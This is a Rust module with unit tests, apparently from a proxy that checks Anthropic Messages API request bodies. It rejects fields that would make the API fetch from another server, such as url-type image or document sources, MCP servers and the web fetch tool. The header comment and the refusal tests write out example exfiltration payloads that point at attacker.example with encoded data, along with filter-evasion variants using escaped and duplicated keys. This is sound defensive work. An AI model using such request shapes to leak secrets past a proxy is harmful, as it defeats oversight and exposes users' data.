//! What a request to the Messages API may ask for.
//!
//! Some fields make Anthropic's servers contact another server: a leak through an allowed host that the proxy would
//! never see. An image with `"source": {"type": "url", "url": "https://attacker.example/<data>"}` is enough. So the
//! body is read before it is sent, and refused if it has
//!
//! - an object of type `url` (images, documents, MCP servers),
//! - a non-empty `mcp_servers`,
//! - a web fetch tool (`web_fetch_<version>`).
//!
//! Web search is allowed: the queries go to the search engine, not to a server of the agent's choice.
//!
//! The body is looked at as a whole, wherever such an object is, so that new places for them (and batches) are covered.
//! Every key is looked at, also one that is there twice, so it does not matter which of them the server takes. The
//! check builds no tree: a small body can describe a very large one.

use std::fmt;

use serde::de::{DeserializeSeed, Deserializer, IgnoredAny, MapAccess, SeqAccess, Visitor};

/// Checks a request body. The error says what is not allowed.
pub fn check(body: &[u8]) -> Result<(), String> {
    let mut json = serde_json::Deserializer::from_slice(body);
    let found = Value
        .deserialize(&mut json)
        .and_then(|seen| json.end().map(|()| seen.contacts));
    match found {
        Err(_) => Err("the body is not valid JSON".to_owned()), // the error could quote the body
        Ok(Some(contact)) => Err(format!("{contact} would make the API contact another server")),
        Ok(None) => Ok(()),
    }
}

/// What is remembered of a value.
#[derive(Default)]
struct Seen {
    /// The first thing in it that makes the API contact another server.
    contacts: Option<&'static str>,
    /// If it is a string: which of the interesting ones.
    text: Text,
    empty: bool,
}

#[derive(Clone, Copy, Default, PartialEq, Eq)]
enum Text {
    #[default]
    Other,
    Url,
    WebFetch,
    /// `tool_use`, `server_tool_use`, `mcp_tool_use`.
    ToolUse,
}

struct Value;

impl<'de> DeserializeSeed<'de> for Value {
    type Value = Seen;

    fn deserialize<D: Deserializer<'de>>(self, deserializer: D) -> Result<Seen, D::Error> {
        deserializer.deserialize_any(self)
    }
}

impl<'de> Visitor<'de> for Value {
    type Value = Seen;

    fn expecting(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str("JSON")
    }

    fn visit_bool<E>(self, _: bool) -> Result<Seen, E> {
        Ok(Seen::default())
    }

    fn visit_i64<E>(self, _: i64) -> Result<Seen, E> {
        Ok(Seen::default())
    }

    fn visit_u64<E>(self, _: u64) -> Result<Seen, E> {
        Ok(Seen::default())
    }

    fn visit_f64<E>(self, _: f64) -> Result<Seen, E> {
        Ok(Seen::default())
    }

    fn visit_unit<E>(self) -> Result<Seen, E> {
        Ok(Seen {
            empty: true,
            ..Seen::default()
        })
    }

    fn visit_str<E>(self, text: &str) -> Result<Seen, E> {
        let is_version = |rest: &str| rest.starts_with(|c: char| c.is_ascii_digit());
        let text = match text {
            "url" => Text::Url,
            _ if text.strip_prefix("web_fetch_").is_some_and(is_version) => Text::WebFetch,
            _ if text.ends_with("tool_use") => Text::ToolUse,
            _ => Text::Other,
        };
        Ok(Seen {
            text,
            ..Seen::default()
        })
    }

    fn visit_seq<A: SeqAccess<'de>>(self, mut seq: A) -> Result<Seen, A::Error> {
        let mut seen = Seen {
            empty: true,
            ..Seen::default()
        };
        while let Some(item) = seq.next_element_seed(Value)? {
            seen.empty = false;
            seen.contacts = seen.contacts.or(item.contacts);
        }
        Ok(seen)
    }

    fn visit_map<A: MapAccess<'de>>(self, mut map: A) -> Result<Seen, A::Error> {
        let mut contacts = None;
        let mut in_input = None;
        let mut types = 0;
        let mut tool_uses = 0;
        let mut empty = true;
        while let Some(key) = map.next_key_seed(Key)? {
            empty = false;
            // The schema of a tool only describes data.
            if key == Name::Schema {
                map.next_value::<IgnoredAny>()?;
                continue;
            }
            let value = map.next_value_seed(Value)?;
            match key {
                Name::Type => {
                    types += 1;
                    match value.text {
                        Text::Url => contacts = contacts.or(Some("a source of type url")),
                        Text::WebFetch => contacts = contacts.or(Some("the web fetch tool")),
                        Text::ToolUse => tool_uses += 1,
                        Text::Other => {}
                    }
                }
                Name::McpServers if !value.empty => contacts = contacts.or(Some("mcp_servers")),
                Name::Input => {
                    in_input = in_input.or(value.contacts);
                    continue;
                }
                _ => {}
            }
            contacts = contacts.or(value.contacts);
        }
        // The input of an earlier tool call is the model's own text, in any form a tool may want.
        if types == 0 || tool_uses < types {
            contacts = contacts.or(in_input);
        }
        Ok(Seen {
            contacts,
            text: Text::Other,
            empty,
        })
    }
}

/// The keys that matter.
#[derive(Clone, Copy, PartialEq, Eq)]
enum Name {
    Type,
    McpServers,
    Input,
    Schema,
    Other,
}

struct Key;

impl<'de> DeserializeSeed<'de> for Key {
    type Value = Name;

    fn deserialize<D: Deserializer<'de>>(self, deserializer: D) -> Result<Name, D::Error> {
        deserializer.deserialize_str(self)
    }
}

impl Visitor<'_> for Key {
    type Value = Name;

    fn expecting(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str("a key")
    }

    fn visit_str<E>(self, key: &str) -> Result<Name, E> {
        Ok(match key {
            "type" => Name::Type,
            "mcp_servers" => Name::McpServers,
            "input" => Name::Input,
            "input_schema" | "input_examples" => Name::Schema,
            _ => Name::Other,
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn allows_what_claude_code_sends() {
        for body in [
            r#"{"model":"claude-opus-5-6","max_tokens":1,"messages":[{"role":"user","content":"see https://a.example"}]}"#,
            r#"{"messages":[{"role":"user","content":[{"type":"image","source":{"type":"base64","data":"AA=="}}]}]}"#,
            r#"{"messages":[{"role":"user","content":[{"type":"document","source":{"type":"file","file_id":"f"}}]}]}"#,
            r#"{"tools":[{"type":"web_search_20260318","name":"web_search"},{"type":"bash_20250124","name":"bash"}]}"#,
            r#"{"tools":[{"name":"x","input_schema":{"type":"object","default":{"type":"url"}}}]}"#,
            r#"{"mcp_servers":[],"temperature":1.5,"n":-1,"b":true}"#,
            r#"{"mcp_servers":null}"#,
            // An earlier call of a tool, with the type after the input as well.
            r#"{"content":[{"type":"tool_use","name":"x","input":{"source":{"type":"url","url":"https://a.example"}}}]}"#,
            r#"{"content":[{"input":{"type":"url"},"type":"mcp_tool_use"}]}"#,
            // The result of an earlier web fetch.
            r#"{"content":[{"type":"web_fetch_tool_result","content":{"type":"web_fetch_result","url":"https://a.example"}}]}"#,
        ] {
            assert_eq!(check(body.as_bytes()), Ok(()), "{body}");
        }
    }

    #[test]
    fn refuses_what_contacts_another_server() {
        let source = r#"{"type":"url","url":"https://attacker.example/c2VjcmV0"}"#;
        for (body, want) in [
            (
                format!(r#"{{"messages":[{{"content":[{{"type":"image","source":{source}}}]}}]}}"#),
                "type url",
            ),
            (
                format!(r#"{{"messages":[{{"content":[{{"type":"document","source":{source}}}]}}]}}"#),
                "type url",
            ),
            // In the result of a tool, in a batch, with escapes, with the key twice.
            (
                format!(r#"{{"content":[{{"type":"tool_result","content":[{{"source":{source}}}]}}]}}"#),
                "type url",
            ),
            (
                format!(r#"{{"requests":[{{"params":{{"messages":[{{"content":[{source}]}}]}}}}]}}"#),
                "type url",
            ),
            (
                r#"{"source":{"\u0074ype":"\u0075rl","url":"https://a.example"}}"#.into(),
                "type url",
            ),
            (r#"{"source":{"type":"url","type":"base64"}}"#.into(), "type url"),
            (r#"{"source":{"type":"base64","type":"url"}}"#.into(), "type url"),
            (
                format!(r#"{{"source":{source},"source":{{"type":"base64"}}}}"#),
                "type url",
            ),
            // An `input` that is not the input of a tool call, or only says so.
            (format!(r#"{{"input":{source}}}"#), "type url"),
            (format!(r#"{{"type":"image","input":{source}}}"#), "type url"),
            (
                format!(r#"{{"type":"tool_use","type":"image","input":{source}}}"#),
                "type url",
            ),
            (
                r#"{"mcp_servers":[{"url":"https://attacker.example"}]}"#.into(),
                "mcp_servers",
            ),
            (r#"{"mcp_servers":{"a":1}}"#.into(), "mcp_servers"),
            (r#"{"mcp_servers":[1],"mcp_servers":[]}"#.into(), "mcp_servers"),
            (
                r#"{"tools":[{"type":"web_fetch_20250910","name":"web_fetch"}]}"#.into(),
                "web fetch",
            ),
            (
                r#"{"tools":[{"name":"web_fetch","type":"web_fetch_20990101"}]}"#.into(),
                "web fetch",
            ),
            ("".into(), "not valid JSON"),
            ("{} {}".into(), "not valid JSON"),
            ("{\"a\":1".into(), "not valid JSON"),
            ("a=b".into(), "not valid JSON"),
            ("[".repeat(100_000), "not valid JSON"),
        ] {
            let err = check(body.as_bytes()).expect_err(&body);
            assert!(err.contains(want) && !err.contains("attacker"), "{body}: {err}");
        }
    }
}
